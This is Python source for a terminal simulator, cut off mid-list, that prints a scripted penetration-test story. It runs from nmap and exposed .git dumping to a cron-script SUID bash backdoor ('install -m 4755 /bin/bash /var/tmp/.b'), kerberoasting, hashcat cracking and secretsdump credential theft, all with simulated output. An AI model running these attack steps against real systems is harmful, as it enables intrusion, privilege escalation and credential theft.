"""The longer storylines, written in Python because they calculate a lot."""
import re
import time
from math import isqrt

from .engine import R, c, dur, hx


def nmap_start(sh):
    # Fedora ships nmap 7.92
    sh.wait(.3, .7)
    sh.out("Starting Nmap 7.92 ( https://nmap.org ) at " + sh.t.fmt("%Y-%m-%d %H:%M %Z"))
    return sh.t.t


def nmap_stats(sh, t0, total, kind, points):
    """The operator hits space now and then to check progress."""
    for p in points:
        sh.t.sleep(max(.1, t0 + total * p - sh.t.t))
        el = sh.t.t - t0
        pct = min(99.0, p * 100 * R.uniform(.96, 1.02))
        left = el * (100 - pct) / pct
        etc = time.strftime("%H:%M", time.localtime(sh.t.t + left))
        sh.out(f"Stats: {dur(el)} elapsed; 0 hosts completed (1 up), 1 undergoing {kind}")
        sh.out(f"{kind} Timing: About {pct:.2f}% done; ETC: {etc} ({dur(left)} remaining)")
    sh.t.sleep(max(.1, t0 + total - sh.t.t))


def ls_dirs(items):
    return "  ".join(c("1;34", i[:-1]) if i.endswith("/") else i for i in items)


# -- campaign 1: web server, then the domain ------------------------------
def web(sh, w):
    P, ip = w.fqdn("portal"), w.ip["portal"]
    stg = w.fqdn("staging")
    sh.cmd(f"mkdir -p work/{w.org} && cd $_")
    sh.cwd = f"~/work/{w.org}"
    sh.start_notes(f"# {w.org} internal test, scope {w.net}.0/24")
    sh.cmd("ip -br a")
    sh.lines(f"""
lo               UNKNOWN        127.0.0.1/8 ::1/128 
{sh.conf.interface:<17}UP             {w.lan}/24 fe80::{hx(4)}:{hx(4)}:{hx(4)}:{hx(4)}/64 
tun0             UNKNOWN        {w.me}/24 fe80::{hx(4)}:{hx(4)}:{hx(4)}:{hx(4)}/64 """)
    sh.cmd(f"sudo nmap -sn {w.net}.0/24 -oA sweep")
    t0 = nmap_start(sh)
    sh.wait(3, 6)
    hosts = sorted(w.ip.items(), key=lambda kv: int(kv[1].split(".")[3]))
    for n, a in hosts:
        sh.out(f"Nmap scan report for {w.fqdn(n)} ({a})")
        sh.out(f"Host is up (0.0{R.randint(11, 39)}s latency).", .03)
    sh.out(f"Nmap done: 256 IP addresses ({len(hosts)} hosts up) scanned in {sh.t.t - t0:.2f} seconds")
    sh.cmd("grep Up sweep.gnmap | cut -d' ' -f2 | tee hosts.txt", (4, 9))
    for _, a in hosts:
        sh.out(a)

    sh.cmd(f"sudo nmap -sS -p- --min-rate 2000 {ip} -oA portal-tcp", (3, 7))
    t0 = nmap_start(sh)
    nmap_stats(sh, t0, R.uniform(28, 45), "SYN Stealth Scan", sorted(R.uniform(.2, .85) for _ in range(R.randint(1, 2))))
    sh.lines(f"""
Nmap scan report for {P} ({ip})
Host is up (0.0{R.randint(12, 30)}s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
9100/tcp open  jetdirect
""")
    sh.out(f"\nNmap done: 1 IP address (1 host up) scanned in {sh.t.t - t0:.2f} seconds")
    sh.cmd(f"«sudo nmap »-sCV -p22,80,9100 {ip} -oA portal-svc", (3, 7))
    t0 = nmap_start(sh)
    sh.wait(11, 17)
    fp = lambda: ":".join(hx(2) for _ in range(16))
    sh.lines(f"""
Nmap scan report for {P} ({ip})
Host is up (0.0{R.randint(12, 30)}s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 {fp()} (ECDSA)
|_  256 {fp()} (ED25519)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://{P}/
9100/tcp open  http    Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
|_http-title: Node Exporter
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .""")
    sh.out(f"Nmap done: 1 IP address (1 host up) scanned in {sh.t.t - t0:.2f} seconds")

    sh.cmd(f"curl -sI http://{P}/", (5, 12))
    sh.wait(.05, .2)
    sh.lines(f"""
HTTP/1.1 302 FOUND
Server: nginx/1.18.0 (Ubuntu)
Date: {time.strftime('%a, %d %b %Y %H:%M:%S GMT', time.gmtime(sh.t.t))}
Content-Type: text/html; charset=utf-8
Content-Length: 199
Connection: keep-alive
Location: /login?next=%2F
Vary: Cookie
""")
    sh.out()
    sh.cmd(f"ffuf -w ~/lists/«subdomains-top1million-5000.txt» -u http://{ip}/ -H 'Host: FUZZ.{w.dom}' -fs 178", (4, 9))
    ffuf(sh, w, ip)
    sh.cmd(f"echo '{ip} {stg}' | sudo tee -a /etc/hosts", (2, 5))
    if sh.t.t > sh.sudo_until:
        sh.secret(f"[sudo] password for {sh.user}: ")
        sh.sudo_until = sh.t.t + 300
    sh.out(f"{ip} {stg}")
    sh.cmd(f"curl -s http://{stg}/ | head -20")
    sh.wait(.1, .3)
    sh.lines(f"""
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>{w.Org} Portal (staging)</title>
  <link rel="stylesheet" href="/static/css/main.css?v=1.8.2">
</head>
<body class="login">
  <!-- build 1.8.2-rc1 -->
  <form method="post" action="/login">
    <input type="hidden" name="csrf_token" value="{hx(40)}">""")
    sh.cmd(f"curl -s http://{stg}/robots.txt", (4, 9))
    sh.lines("User-agent: *\nDisallow: /")
    sh.cmd(f"«curl -s http://{stg}/».git/HEAD", (1, 3))
    sh.wait(.05, .15)
    sh.out("ref: refs/heads/main")
    sh.cmd(f"git-dumper http://{stg}/.git/ src", (2, 4))
    B = f"http://{stg}/.git/"
    sh.wait(.5, 1)
    sh.out(f"[-] Testing {B}HEAD [200]", .1)
    sh.out(f"[-] Testing {B} [403]", .1)
    sh.out("[-] Fetching common files", .1)
    for f, s in (("../.gitignore", 404), ("COMMIT_EDITMSG", 200), ("description", 200),
                 ("hooks/applypatch-msg.sample", 200), ("hooks/post-commit.sample", 404),
                 ("hooks/pre-commit.sample", 200), ("hooks/update.sample", 200),
                 ("index", 200), ("info/exclude", 200), ("objects/info/packs", 404)):
        sh.out(f"[-] Fetching {(B + f).replace('.git/../', '')} [{s}]", .03)
    sh.out("[-] Finding refs/", .1)
    for f, s in (("FETCH_HEAD", 404), ("ORIG_HEAD", 200), ("config", 200), ("logs/HEAD", 200),
                 ("logs/refs/heads/main", 200), ("packed-refs", 404), ("refs/heads/main", 200)):
        sh.out(f"[-] Fetching {B}{f} [{s}]", .03)
    sh.out("[-] Finding packs", .1)
    sh.out("[-] Finding objects", .2)
    sh.out("[-] Fetching objects", .1)
    for _ in range(R.randint(70, 130)):
        sh.out(f"[-] Fetching {B}objects/{hx(2)}/{hx(38)} [200]", R.choice([0, 0, .02, .08]))
    sh.out("[-] Running git checkout .", .3)
    sh.out("Updated 41 paths from the index")

    sh.cmd("cd src && ls")
    sh.cwd += "/src"
    sh.out(ls_dirs(["app/", "deploy/", "docker-compose.yml", "migrations/", "README.md",
                    "requirements.txt", "tests/", "wsgi.py"]))
    sh.cmd("git log --oneline | head", (2, 4))
    hs = [hx(7) for _ in range(9)]
    msgs = ["fix redirect loop after session timeout", "bump gunicorn", "staging vhost",
            "ldap: retry on connection reset", "move secrets out of repo", "add csv export for invoices",
            "backup job", "ldap login", "initial import"]
    for h, m in zip(hs, msgs):
        sh.out(f"{h} {m}")
    sh.cmd(f"git show {hs[4]}", (3, 6))
    sh.lines(c("33", f"commit {hs[4]}{hx(33)}") + f"""
Author: {w.person(1)} <{w.users[1]}@{w.dom}>
Date:   {time.strftime('%a %b %-d 16:41:07 %Y %z', time.localtime(sh.t.t - 86400 * R.randint(60, 200)))}

    move secrets out of repo

""" + c("1", "diff --git a/deploy/portal.env b/deploy/portal.env") + "\n"
        + c("1", "deleted file mode 100644") + "\n" + c("1", f"index {hx(7)}..0000000") + "\n"
        + c("1", "--- a/deploy/portal.env") + "\n" + c("1", "+++ /dev/null") + "\n"
        + c("36", "@@ -1,6 +0,0 @@") + "\n"
        + "\n".join(c("31", x) for x in (
            "-FLASK_ENV=production", f"-SECRET_KEY={hx(48)}",
            f"-DATABASE_URL=postgresql://deploy:{w.db_pw}@127.0.0.1:5432/portal",
            "-REDIS_URL=redis://127.0.0.1:6379/0", "-LDAP_CONFIG=/etc/portal/ldap.ini", "-WORKERS=4")))
    sh.cmd("cd ..", (6, 12))
    sh.cwd = f"~/work/{w.org}"
    sh.echo_note(f"staging .git exposed, db creds in history ({hs[4]}): deploy / {w.db_pw}")
    sh.cmd(f"ssh deploy@{P}", (2, 5))
    sh.wait(.3, .6)
    sh.out(f"The authenticity of host '{P} ({ip})' can't be established.")
    key = "".join(R.choice("ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz0123456789+/") for _ in range(43))
    sh.out(f"ED25519 key fingerprint is SHA256:{key}.")
    sh.out("This key is not known by any other names.")
    sh.out("Are you sure you want to continue connecting (yes/no/[fingerprint])? ", end="")
    sh.wait(1, 2)
    sh.type("yes", typos=False)
    sh.out()
    sh.out(f"Warning: Permanently added '{P}' (ED25519) to the list of known hosts.")
    sh.secret(f"deploy@{P}'s password: ")
    sh.wait(.4, .9)
    portal_shell(sh, w)


def ffuf(sh, w, ip):
    sh.wait(.1, .2)
    sh.out(r"""
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________
""")
    for k, v in (("Method", "GET"), ("URL", f"http://{ip}/"),
                 ("Wordlist", f"FUZZ: /home/{sh.user}/lists/subdomains-top1million-5000.txt"),
                 ("Header", f"Host: FUZZ.{w.dom}"), ("Follow redirects", "false"), ("Calibration", "false"),
                 ("Timeout", "10"), ("Threads", "40"),
                 ("Matcher", "Response status: 200-299,301,302,307,401,403,405,500"),
                 ("Filter", "Response size: 178")):
        sh.out(f" :: {k:<16} : {v}")
    sh.out("________________________________________________\n")
    total, n, t0 = 4989, 0, sh.t.t
    hits = [(R.randint(80, 400), "portal", 302, 199, 18, 6), (R.randint(1200, 3500), "staging", 200, 2741, 611, 74)]
    cols = sh.t.size().columns
    while n < total:
        sh.wait(.1, .13)
        n = min(total, n + R.randint(38, 72))
        while hits and n > hits[0][0]:
            _, name, st, sz, wd, ln = hits.pop(0)
            sh.out(f"\r\x1b[2K{c('32' if st == 200 else '34', name):<33} [Status: {st}, Size: {sz}, Words: {wd}, Lines: {ln}, Duration: {R.randint(15, 60)}ms]")
        el = sh.t.t - t0
        line = f":: Progress: [{n}/{total}] :: Job [1/1] :: {int(n / el)} req/sec :: Duration: [{dur(el)}] :: Errors: 0 ::"
        sh.out("\r\x1b[2K" + line[:cols - 1], end="")
    sh.out()


def portal_shell(sh, w):
    kern = f"5.15.0-{R.randint(118, 134)}-generic"
    pids = R.randint(700, 990)
    now = sh.t.t
    sh.lines(f"""
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux {kern} x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

  System load:  0.0{R.randint(1, 9)}               Processes:             {R.randint(118, 160)}
  Usage of /:   {R.randint(31, 78)}.{R.randint(1, 9)}% of 38.09GB   Users logged in:       0
  Memory usage: {R.randint(22, 61)}%               IPv4 address for ens18: {w.ip['portal']}
  Swap usage:   0%

{R.randint(12, 64)} updates can be applied immediately.
To see these additional updates run: apt list --upgradable

""")
    sh.out(f"Last login: {time.strftime('%a %b %e %H:%M:%S %Y', time.localtime(now - 86400 * R.randint(3, 11) - R.randint(0, 9999)))} from {w.net}.{R.randint(100, 250)}")
    base = c("1;32", "deploy@portal") + ":"
    def at(d):
        sh.remote = base + c("1;34", d) + "$ "
    at("~")
    sh.cmd("id", (1, 2))
    sh.out("uid=1001(deploy) gid=1001(deploy) groups=1001(deploy),998(backup-ops)")
    sh.cmd("sudo -l", (1, 2))
    sh.secret("[sudo] password for deploy: ")
    sh.out("Sorry, user deploy may not run sudo on portal.")
    sh.cmd("ss -tln")
    sh.lines("""
State    Recv-Q   Send-Q     Local Address:Port     Peer Address:Port  Process  
LISTEN   0        511              0.0.0.0:80            0.0.0.0:*              
LISTEN   0        2048           127.0.0.1:8000          0.0.0.0:*              
LISTEN   0        4096       127.0.0.53%lo:53            0.0.0.0:*              
LISTEN   0        128              0.0.0.0:22            0.0.0.0:*              
LISTEN   0        244            127.0.0.1:5432          0.0.0.0:*              
LISTEN   0        511            127.0.0.1:6379          0.0.0.0:*              
LISTEN   0        4096                   *:9100                *:*              
LISTEN   0        128                 [::]:22               [::]:*              """)
    sh.cmd("cat /etc/portal/«ldap.ini»", (3, 7))
    sh.out("cat: /etc/portal/ldap.ini: Permission denied")
    ini = f"""[ldap]
uri = ldap://{w.fqdn('dc01')}
base_dn = {','.join('DC=' + x for x in w.dom.split('.'))}
bind_dn = {w.org.upper()[:15]}\\svc_portal
bind_pw = {w.ldap_pw}
user_filter = (&(objectClass=user)(sAMAccountName=%s))"""
    sh.cmd("ls -la /etc/portal/", (1, 2.5))
    d = lambda k: time.strftime("%b %e %H:%M", time.localtime(now - 86400 * k - k * 5417 % 36000))
    sh.lines(f"""
total 16
drwxr-xr-x   2 root root   4096 {d(80)} .
drwxr-xr-x 104 root root   4096 {d(6)} ..
-rw-r-----   1 root portal  {len(ini) + 1} {d(80)} ldap.ini
-rw-r--r--   1 root root    388 {d(80)} logging.yml""".replace(" .\n", " " + c("1;34", ".") + "\n").replace(" ..\n", " " + c("1;34", "..") + "\n"))
    sh.cmd("ps aux | grep -v '\\]$' | tail -12", (2, 5))
    today = time.strftime("%b%d", time.localtime(now - 86400 * 6))
    for u, pid, vsz, rss, cmd in (
            ("postgres", pids + 11, 218032, 29440, "/usr/lib/postgresql/14/bin/postgres -D /var/lib/postgresql/14/main"),
            ("redis", pids + 20, 66100, 6912, "/usr/bin/redis-server 127.0.0.1:6379"),
            ("root", pids + 44, 55216, 1660, "nginx: master process /usr/sbin/nginx -g daemon on; master_process on;"),
            ("www-data", pids + 45, 55880, 5668, "nginx: worker process"),
            ("portal", pids + 71, 34504, 26112, "/srv/portal/venv/bin/python3 /srv/portal/venv/bin/gunicorn -w 4 wsgi:app"),
            ("portal", pids + 83, 412960, 71936, "/srv/portal/venv/bin/python3 /srv/portal/venv/bin/gunicorn -w 4 wsgi:app")):
        sh.out(f"{u:<9}{pid:>7}  0.0  {rss / 81920:.1f} {vsz:>6} {rss:>5} ?        S    {today}   0:{R.randint(10, 59)} {cmd}")
    p2 = R.randint(41000, 88000)
    clk = sh.t.fmt("%H:%M")
    sh.out(f"deploy  {p2:>8}  0.0  0.0   8664  5376 pts/0    Ss   {clk}   0:00 -bash")
    sh.out(f"deploy  {p2 + 61:>8}  0.0  0.0  10072  1600 pts/0    R+   {clk}   0:00 ps aux")
    cron = "*/2 * * * * root /opt/backup/run.sh >> /var/log/backup.log 2>&1"
    script = '''#!/bin/bash
set -e
STAMP=$(date +%F-%H%M)
sudo -u postgres pg_dump portal | gzip > /var/backups/portal-$STAMP.sql.gz
find /var/backups -name 'portal-*.gz' -mmin +1440 -delete'''
    sh.cmd("ls -l /etc/cron.d/", (3, 6))
    sh.lines(f"total 8\n-rw-r--r-- 1 root root 201 Jan  8  2022 e2scrub_all\n"
             f"-rw-r--r-- 1 root root  {len(cron) + 1} {d(75)} portal-backup")
    sh.cmd("cat /etc/cron.d/«portal-backup»", (1, 2))
    sh.out(cron)
    sh.cmd("ls -l /opt/backup/", (1, 2))
    sh.lines(f"total 4\n-rwxrwxr-x 1 root backup-ops {len(script) + 1} {d(75)} " + c("1;32", "run.sh"))
    sh.cmd("cat /opt/backup/run.sh", (1, 2))
    sh.lines(script)
    sh.cmd("cp /opt/backup/run.sh /tmp/.run.bak", (5, 10))
    sh.cmd("echo 'install -m 4755 /bin/bash /var/tmp/.b' >> /opt/backup/run.sh", (2, 4))
    due = (int(sh.t.t) // 120 + 1) * 120 + 2
    text, think = "ls -l /var/tmp/.b", (2, 4)
    while sh.t.t + 35 < due:
        sh.cmd(text, think)
        if text == "date":
            sh.out(sh.t.fmt("%a %b %e %I:%M:%S %p %Z %Y"))
        else:
            sh.out("ls: cannot access '/var/tmp/.b': No such file or directory")
        text, think = R.choice(["«ls -l /var/tmp/.b»", "«ls -l /var/tmp/.b»", "date"]), (9, 24)
    sh.t.sleep(max(0, due - sh.t.t))
    sh.cmd("«ls -l /var/tmp/.b»", (1, 3))
    made = time.strftime("%b %e %H:%M", time.localtime(due))
    sh.out(f"-rwsr-xr-x 1 root root 1396520 {made} " + c("37;41", "/var/tmp/.b"))
    sh.cmd("/var/tmp/.b -p", (1, 2))
    sh.remote = ".b-5.1# "
    sh.cmd("id", (.6, 1.5))
    sh.out("uid=1001(deploy) gid=1001(deploy) euid=0(root) groups=1001(deploy),998(backup-ops)")
    sh.cmd("cat /etc/portal/ldap.ini", (1, 2))
    sh.lines(ini)
    sh.cmd("cat /tmp/.run.bak > /opt/backup/run.sh; rm /tmp/.run.bak /var/tmp/.b", (5, 10))
    sh.cmd("tail -2 /opt/backup/run.sh", (1, 2))
    sh.lines("\n".join(script.split("\n")[-2:]))
    sh.cmd("exit", (1, 2))
    sh.out("exit")
    at("~")
    sh.cmd("«exit»", (.4, 1))
    sh.out("logout")
    sh.out(f"Connection to {w.fqdn('portal')} closed.")
    sh.remote = None


def nxc(sh, ip, host, mark, msg):
    col = {"*": "1;34", "+": "1;32", "-": "1;31"}.get(mark)
    pre = f"{c('1;34', 'SMB')}         {ip:<15} 445    {host.upper():<16} "
    sh.out(pre + (c(col, f"[{mark}]") + " " if col else "") + msg)


def nxc_info(sh, w, ip, host, build="Windows Server 2022 Build 20348"):
    sign = host == "dc01"
    nxc(sh, ip, host, "*", f"{build} x64 (name:{host.upper()}) (domain:{w.dom}) (signing:{sign}) (SMBv1:False)")


def domain(sh, w):
    nb = w.org.upper()[:15]
    sh.echo_note(f"root on portal via writable cron script. ldap bind: svc_portal")
    n = w.ldap_pw.split("!")[1]
    sh.cmd(f"nxc smb {w.dc} -u svc_portal -p \"{w.ldap_pw}\"", (2, 5))
    sh.out(f"bash: !{n}: event not found")
    sh.cmd(f"«nxc smb {w.dc} -u svc_portal -p »'{w.ldap_pw}'", (1, 2.5))
    sh.wait(1.2, 2)
    nxc_info(sh, w, w.dc, "dc01")
    sh.wait(.2, .5)
    nxc(sh, w.dc, "dc01", "+", f"{w.dom}\\svc_portal:{w.ldap_pw} ")
    sh.cmd(f"«nxc smb {w.dc} -u svc_portal -p '{w.ldap_pw}'» --users", (1, 3))
    sh.wait(1.2, 2)
    nxc_info(sh, w, w.dc, "dc01")
    sh.wait(.2, .5)
    nxc(sh, w.dc, "dc01", "+", f"{w.dom}\\svc_portal:{w.ldap_pw} ")
    sh.wait(.2, .5)
    nxc(sh, w.dc, "dc01", "", c("1;33", f"{'-Username-':<30}{'-Last PW Set-':<20}{'-BadPW-':<8}-Description-"))
    desc = {"Administrator": "Built-in account for administering the computer/domain",
            "Guest": "Built-in account for guest access to the computer/domain",
            "krbtgt": "Key Distribution Center Service Account", "svc_sql": "MSSQL service"}
    users = ["Administrator", "Guest", "krbtgt", w.da] + w.users + ["svc_portal", "svc_sql"]
    for u in users:
        when = "<never>" if u == "Guest" else time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(sh.t.t - R.randint(10, 900) * 86400 - R.randint(0, 40000)))
        nxc(sh, w.dc, "dc01", "", f"{u:<30}{when:<20}{R.choice([0, 0, 0, 0, 1]):<8}{desc.get(u, '')}")
    nxc(sh, w.dc, "dc01", "*", f"Enumerated {len(users)} local users: {nb}")

    shares(sh, w)
    sh.cmd(f"GetUserSPNs.py {w.dom}/svc_portal:'{w.ldap_pw}' -dc-ip {w.dc} -request -outputfile tgs.txt", (5, 10))
    sh.wait(1, 1.8)
    sh.out("Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies \n")
    spn = f"MSSQLSvc/{w.fqdn('sql01')}:1433"
    pls = time.strftime("%Y-%m-%d %H:%M:%S.", time.localtime(sh.t.t - 700 * 86400 - R.randint(0, 40000))) + str(R.randint(100000, 999999))
    ll = time.strftime("%Y-%m-%d %H:%M:%S.", time.localtime(sh.t.t - 40000)) + str(R.randint(100000, 999999))
    L = len(spn)
    sh.out(f"{'ServicePrincipalName':<{L}}  Name     MemberOf  {'PasswordLastSet':<26}  {'LastLogon':<26}  Delegation ")
    sh.out(f"{'-' * L}  -------  --------  {'-' * 26}  {'-' * 26}  ----------")
    sh.out(f"{spn}  svc_sql            {pls}  {ll}             ")
    sh.out("\n\n")
    sh.wait(.3, .8)
    sh.out("[-] CCache file is not found. Skipping...")
    sh.cmd("hashcat -m 13100 tgs.txt ~/lists/rockyou.txt -r /usr/share/hashcat/rules/«best64.rule»", (3, 6))
    crack(sh, w, f"$krb5tgs$23$*svc_sql${w.dom.upper()}${w.dom}/svc_sql*${hx(32)}${hx(2 * R.randint(1040, 1090))}")
    sh.cmd(f"nxc smb hosts.txt -u svc_sql -p '{w.sql_pw}'", (3, 6))
    sh.wait(1.5, 2.5)
    wins = [h for h in ("fs01", "sql01", "wsus01", "print01", "dc01")]
    R.shuffle(wins)
    for h in wins:
        nxc_info(sh, w, w.ip[h], h)
        sh.wait(.02, .2)
    R.shuffle(wins)
    for h in wins:
        sh.wait(.05, .4)
        nxc(sh, w.ip[h], h, "+", f"{w.dom}\\svc_sql:{w.sql_pw} " + (c("1;33", "(Pwn3d!)") if h == "sql01" else ""))
    sh.cmd(f"secretsdump.py {w.dom}/svc_sql:'{w.sql_pw}'@{w.ip['sql01']}", (3, 7))
    sh.wait(.8, 1.4)
    lm = "aad3b435b51404eeaad3b435b51404ee"
    empty = "31d6cfe0d16ae931b73c59d7e0c089c0"
    sh.out("Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies \n")
    sh.wait(.4, .9)
    sh.out("[*] Service RemoteRegistry is in stopped state", .3)
    sh.out("[*] Starting service RemoteRegistry", 1)
    sh.out(f"[*] Target system bootKey: 0x{hx(32)}", .8)
    sh.out("[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)", .3)
    sh.out(f"Administrator:500:{lm}:{hx(32)}:::", .05)
    sh.out(f"Guest:501:{lm}:{empty}:::", .05)
    sh.out(f"DefaultAccount:503:{lm}:{empty}:::", .05)
    sh.out(f"WDAGUtilityAccount:504:{lm}:{hx(32)}:::", .8)
    sh.out("[*] Dumping cached domain logon information (domain/username:hash)", .2)
    for u in (w.da, w.users[2]):
        sh.out(f"{w.dom.upper()}/{u}:$DCC2$10240#{u}#{hx(32)}: ({time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime(sh.t.t - R.randint(3, 60) * 86400 - R.randint(0, 40000)))}+00:00)", .05)
    sh.wait(.3, .8)
    sh.out("[*] Dumping LSA Secrets", .3)
    sh.out("[*] $MACHINE.ACC ", .05)
    sh.out(f"{nb}\\SQL01$:aes256-cts-hmac-sha1-96:{hx(64)}")
    sh.out(f"{nb}\\SQL01$:aes128-cts-hmac-sha1-96:{hx(32)}")
    sh.out(f"{nb}\\SQL01$:{lm}:{hx(32)}:::", .1)
    sh.out(f"[*] DPAPI_SYSTEM \ndpapi_machinekey:0x{hx(40)}\ndpapi_userkey:0x{hx(40)}", .1)
    sh.out("[*] _SC_MSSQLSERVER ", .05)
    sh.out(f"{nb}\\svc_sql:{w.sql_pw}", .1)
    sh.out("[*] _SC_VeeamAgent ", .05)
    sh.out(f"{nb}\\{w.da}:{w.da_pw}", .2)
    sh.out("[*] Cleaning up... ", .8)
    sh.out("[*] Stopping service RemoteRegistry", .4)
    sh.cmd(f"nxc smb {w.dc} -u {w.da} -p '{w.da_pw}'", (4, 9))
    sh.wait(1.2, 2)
    nxc_info(sh, w, w.dc, "dc01")
    sh.wait(.3, .7)
    nxc(sh, w.dc, "dc01", "+", f"{w.dom}\\{w.da}:{w.da_pw} " + c("1;33", "(Pwn3d!)"))
    sh.notes([f"{sh.t.fmt('%H:%M')} kerberoast svc_sql -> local admin sql01",
              f"veeam agent on sql01 runs as {w.da} (DA), pw in LSA secrets",
              "stop here, dcsync not in scope. call client in the morning"])
    report(sh, w)


def crack(sh, w, h):
    t0 = sh.t.t
    started = sh.t.fmt("%a %b %e %H:%M:%S %Y")
    rate = R.uniform(7.2e6, 9.6e6)
    ks = 14344385 * 77
    sh.wait(.4, .8)
    sh.out("hashcat (v6.2.6) starting\n")
    sh.wait(.8, 1.5)
    sh.lines("""
OpenCL API (OpenCL 3.0 PoCL 6.0  Linux, Release, RELOC, SPIR-V, LLVM 19, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================
* Device #1: cpu-haswell-""" + sh.conf.cpu + """, 13771/27606 MB (4096 MB allocatable), 16MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
""")
    sh.out()
    sh.wait(.5, 1)
    sh.lines("""
Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 77

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory required for this attack: 4 MB
""")
    sh.out()
    sh.wait(1.5, 3)
    sh.lines("""
Dictionary cache hit:
* Filename..: """ + f"/home/{sh.user}/lists/rockyou.txt" + """
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 1104517645
""")
    sh.out()
    t1 = sh.t.t

    def status(st, last):
        el = sh.t.t - t0
        prog = int(rate * (sh.t.t - t1)) // 78848 * 78848
        base = prog // 77
        left = 0 if last else (ks - prog) / rate
        eta = time.strftime("%a %b %e %H:%M:%S %Y", time.localtime(sh.t.t + left))
        mins = lambda s: f"{int(s) // 60} min{'s' if s >= 120 else ''}, {int(s) % 60} secs" if s >= 60 else f"{int(s)} secs"
        short = h[:h.index("*$") + 2 + 12] + "..." + h[-6:]
        for k, v in (("Session", "hashcat"), ("Status", st), ("Hash.Mode", "13100 (Kerberos 5, etype 23, TGS-REP)"),
                     ("Hash.Target", short), ("Time.Started", f"{started} ({mins(el)})"),
                     ("Time.Estimated", f"{eta} ({mins(left)})"), ("Kernel.Feature", "Pure Kernel"),
                     ("Guess.Base", f"File (/home/{sh.user}/lists/rockyou.txt)"),
                     ("Guess.Mod", "Rules (/usr/share/hashcat/rules/best64.rule)"), ("Guess.Queue", "1/1 (100.00%)"),
                     ("Speed.#1", f"{rate / 1e3 * R.uniform(.98, 1.02):>9.1f} kH/s ({R.uniform(7, 9):.2f}ms) @ Accel:1024 Loops:77 Thr:1 Vec:8"),
                     ("Recovered", f"{int(last)}/1 ({int(last) * 100:.2f}%) Digests (total), {int(last)}/1 ({int(last) * 100:.2f}%) Digests (new)"),
                     ("Progress", f"{prog}/{ks} ({prog / ks * 100:.2f}%)"), ("Rejected", f"0/{prog} (0.00%)"),
                     ("Restore.Point", f"{base}/14344385 ({base / 14344385 * 100:.2f}%)"),
                     ("Restore.Sub.#1", "Salt:0 Amplifier:0-77 Iteration:0-77"),
                     ("Candidate.Engine", "Device Generator"),
                     ("Hardware.Mon.#1", f"Temp: {R.randint(78, 88)}c Util: {R.randint(94, 99)}%")):
            sh.out(f"{k:.<17}: {v}")
        sh.out()

    menu = "[s]tatus [p]ause [b]ypass [c]heckpoint [f]inish [q]uit => "
    for _ in range(R.randint(2, 3)):
        sh.out(menu, end="")
        sh.wait(14, 26)
        sh.out("s\n")
        status("Running", False)
    sh.out(menu, end="")
    sh.wait(8, 24)
    sh.out("\r\x1b[K" + h + ":" + w.sql_pw + "\n")
    status("Cracked", True)
    sh.out(f"Started: {started}")
    sh.wait(.8, 1.2)
    sh.out(f"Stopped: {sh.t.fmt('%a %b %e %H:%M:%S %Y')}")


def shares(sh, w):
    fs = w.ip["fs01"]
    sh.cmd(f"nxc smb {fs} -u svc_portal -p '{w.ldap_pw}' --shares", (3, 7))
    sh.wait(1.2, 2)
    nxc_info(sh, w, fs, "fs01")
    sh.wait(.2, .5)
    nxc(sh, fs, "fs01", "+", f"{w.dom}\\svc_portal:{w.ldap_pw} ")
    sh.wait(.3, .8)
    nxc(sh, fs, "fs01", "*", "Enumerated shares")
    for a, b, d in (("Share", "Permissions", "Remark"), ("-----", "-----------", "------"), ("ADMIN$", "", "Remote Admin"),
                    ("C$", "", "Default share"), ("Finance", "", ""), ("IPC$", "READ", "Remote IPC"),
                    ("Public", "READ,WRITE", ""), ("Software", "READ", "Packages and install scripts")):
        nxc(sh, fs, "fs01", "", c("1;33", f"{a:<16}{b:<16}{d}"))
    sh.cmd(f"smbclient //{fs}/Software -U '{w.org.upper()[:15]}\\svc_portal%{w.ldap_pw}'", (3, 6))
    sh.wait(.4, .8)
    sh.out('Try "help" to get a list of possible commands.')

    def smb(line, body=None):
        sh.t.write("smb: \\> ")
        sh.wait(1.5, 4)
        sh.type(line)
        sh.out()
        sh.wait(.1, .4)
        if body:
            sh.lines(body)

    day = lambda k: time.strftime("%a %b %e %H:%M:%S %Y", time.localtime(sh.t.t - k * 86400 - k * 5417 % 36000))
    rows = [(".", "D", 0, 40), ("..", "D", 0, 40), ("7zip", "D", 0, 300), ("Agents", "D", 0, 211), ("deploy-agent.ps1", "A", 2214, 211),
